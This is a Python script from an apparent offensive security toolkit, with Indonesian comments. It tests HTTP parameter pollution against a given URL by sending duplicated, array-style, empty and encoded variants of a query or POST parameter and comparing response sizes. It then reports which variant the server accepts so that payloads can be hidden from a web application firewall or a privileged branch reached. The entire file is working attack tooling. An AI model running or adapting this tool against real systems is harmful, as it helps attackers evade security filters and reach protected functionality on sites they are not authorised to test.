#!/usr/bin/env python3
"""offensive-parameter-pollution - HTTP parameter pollution.

Determines how the server resolves duplicate parameters (first, last, concat),
then uses that knowledge to bypass WAF checks or reach a privileged branch. Also
covers the classic HPP-in-URL vs HPP-in-body mismatch.
"""
import argparse
import os
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net


def raw_url(base, params):
    """Bangun query string manual supaya duplikat tidak di-collapse."""
    parts = []
    for k, v in params:
        parts.append(f"{urllib.parse.quote(k)}={urllib.parse.quote(str(v), safe='')}")
    return base + "?" + "&".join(parts)


def run(a):
    log.banner("parameter pollution")
    base, qs = a.url.split("?", 1)
    params = urllib.parse.parse_qsl(qs)
    if not params:
        log.err("URL butuh parameter")
        return 1
    name, orig = params[0]
    rest = params[1:]
    log.info(f"param uji: {name}={orig}")

    baseline = net.get(a.url, timeout=a.timeout)
    log.info(f"baseline {baseline.status} {baseline.length}b")

    cases = {
        "dup-last": [(name, orig), (name, a.value), *rest],
        "dup-first": [(name, a.value), (name, orig), *rest],
        "array": [(name, orig), (name + "[]", a.value), *rest],
        "empty": [(name, ""), (name, a.value), *rest],
        "semicolon": [(name, f"{orig};{a.value}"), *rest],
        "encoded-amp": [(name, f"{orig}%26{name}={a.value}"), *rest],
    }

    spans = []
    for label, plist in cases.items():
        u = raw_url(base, plist)
        r = net.get(u, timeout=a.timeout)
        spans.append((label, r.status, r.length, abs(r.length - baseline.length)))
        log.ok(f"{label:<12} {r.status} {r.length}b delta={abs(r.length - baseline.length)}")

    # body vs query mismatch
    if a.post_body:
        body_pairs = urllib.parse.parse_qsl(a.post_body)
        r = net.post(a.url, data=a.post_body, timeout=a.timeout)
        log.info(f"body-only: {r.status} {r.length}b")
        dup_body = body_pairs + [(name, a.value)]
        r2 = net.post(a.url, data=urllib.parse.urlencode(dup_body), timeout=a.timeout)
        dup_body2 = [(name, a.value)] + body_pairs
        r3 = net.post(a.url, data=urllib.parse.urlencode(dup_body2), timeout=a.timeout)
        log.ok(f"body dup-last: {r2.status} {r2.length}b")
        log.ok(f"body dup-first: {r3.status} {r3.length}b")

    # kesimpulan sederhana: mana yang paling beda
    if spans:
        spans.sort(key=lambda x: -x[3])
        top = spans[0]
        if top[3] > 16:
            log.ok(f"server memakai nilai dari varian '{top[0]}' (delta {top[3]}b)")
            log.info("pakai varian ini untuk menyembunyikan payload dari WAF")
        else:
            log.warn("nol perbedaan perilaku; server mungkin men-collapse duplikat")

    if a.evidence:
        log.save(a.evidence, "hpp.txt",
                 "\n".join("\t".join(map(str, s)) for s in spans))
    return 0


def add_args(p):
    p.add_argument("url")
    p.add_argument("--value", default="1", help="nilai kedua yang disisipkan")
    p.add_argument("--post-body", default="", help="body form untuk uji HPP di body")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_parameter_pollution", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
